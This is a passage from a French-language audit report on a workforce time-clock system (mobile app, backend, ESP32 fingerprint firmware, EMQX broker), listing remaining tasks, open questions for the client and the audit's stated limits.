31. Réécrire GUIDE-API + README backend + OpenAPI généré depuis les routes.
32. Fractionner les gros fichiers (EmployesScreen 4 238 l.), i18n FR/EN, accessibilité.
33. Rétention : logs_activite, push_alerts, pointages (archivage légal), suppression de compte/données employé.
34. Décider : Expo Router (évoqué dans l'énoncé) vs React Navigation (réel) ; OTA vs mises à jour natives.
35. Runbooks : perte d'appareil, panne Turso, remplacement de pointeuse, restauration de sauvegarde.

---

## 9. Questions ouvertes (regroupées — merci de répondre en une passe)

- **Q1** : L'app d'apprentissage de vocabulaire présente dans `TalentSphere-Mobile/src` et `Pointeuse-Backend/App_code` est-elle un produit séparé ou un résidu ? Peut-elle être supprimée des deux repo (F12) ?
- **Q2** : Le repo `pointeuse-backend` (404 en public) est-il privé ? A-t-il déjà été public un jour ? (calibre l'urgence de F45)
- **Q3 (RÉPONDUE le 2026-12-15)** : firmware fourni (`presenseFP_FP-V3.6.4_production_code`) et audité → F66→F76. Sous-questions restantes : existe-t-il un historique git du firmware ? Quelle est la procédure de flash/pairage sur le terrain (qui saisit le mot de passe MQTT, d'où vient-il) ? Le `.bin` livré correspond-il bien à cette source (V3.6.4 vs FP-V3.6.5) ?
- **Q4** : « Enrôlement Mobile » / dissociation d'appareil (F59) : fonctionnalité à venir ou abandonnée ? À implémenter (table mobile_devices) ou à retirer de l'UI ?
- **Q5** : Le moteur de paie **client** actuel est-il la référence officielle ? Quelle échéance pour la migration serveur (cont labor audit, litiges, multi-appareils) ?
- **Q6** : L'« interdiction QR sur Desktop » évoquée dans l'énoncé de mission : règle métier réelle ? Aucun code ne l'applique — faut-il la rendre serveur (F23) ?
- **Q7** : Qui administre le broker **EMQX** ? Des ACL par appareil et un TLS géré sont-ils possibles sur votre plan (open source) ? (F04)
- **Q8** : Quelle **rétention** des données : durée de conservation des pointages/logs, cadre légal applicable (code du travail Burkina, CNIL-like) ? Suppression de compte employé exigée ?
- **Q9** : JWT 7 jours **sans refresh** : volontaire (contrainte hors-ligne) ? Le mobile repose fortement sur la session longue.
- **Q10** : Multi-devises : la colonne `devise` existe côté employé/entreprise mais l'UI fige « FCFA » (EmployesScreen.js:2530) — besoin réel ou résidu ?

---

## 10. Limites de l'audit (honnêteté intellectuelle)

1. **Firmware ESP32 : audité le 2026-12-15** (`presenseFP_FP-V3.6.4_production_code`, 15 fichiers, ~2 900 lignes de code). Limites résiduelles : comportement réel du capteur AS608 non testé sur matériel ; ACL/quotas EMQX réels inconnus (Q7) ; `.bin` de prod non comparé à la source (pas de build reproductible vérifiable, firmware sans git) ; pas de test d'intrusion matériel (extraction flash réelle non effectuée).
2. **Configuration EMQX** (ACL, certificats, quotas de sessions, plan) non visible depuis le code.
3. **Turso de production non inspecté** (aucune connexion tentée) : le schéma réel est déduit de `db.js` (CREATE/ALTER au démarrage) et peut avoir divergé (données orphelines de migrations abandonnées).
4. **Render** (plan, redémarrages, variables d'environnement réelles, logs) et **GitHub** (secrets, branch protection, visibilité passée des repo) non inspectés — la confidentialité de `pointeuse-backend` est déduite d'un 404.
5. **Lecture non exhaustive** des gros fichiers : `RapportsScreen` (1 931 l.), `PointagesScreen` (873 l.), `UtilisateursScreen` (1 670 l.), `PointeusesScreen` (1 048 l.), `EmployesScreen` (~30 % lu), écrans Desktop (miroir du Mobile), `exportReports.js` (seule la divergence 251 l. est quantifiée), `QrCameraScannerModal`, `SignaturePad`, contextes Theme/Scope/Notification, hooks, `electron/dev.mjs`. Les chemins critiques (auth, RBAC, pointage, paie, IoT, données) ont tous été lus intégralement.
6. **`pointages.db`** (SQLite local à la racine du backend) non inspecté (binaire).
7. **Aucun test d'exécution** : audit 100 % statique. Comportements runtime (cold start Render, quota Turso réels, EMQX, EAS/OTA, builds) non vérifiés en condition.
8. Exclusions volontaires : `node_modules`, `dist/`, `.expo/`, `.aistudio/`, `assets/` (artefacts/build — cités comme constats de propreté seulement).
9. Les **versions de dépendances** ont été relevées (package.json des 3 repo) mais pas de recherche de CVE (pas d'`npm audit` exécuté — hors périmètre lecture stricte ? un audit de vulnérabilités reste à faire).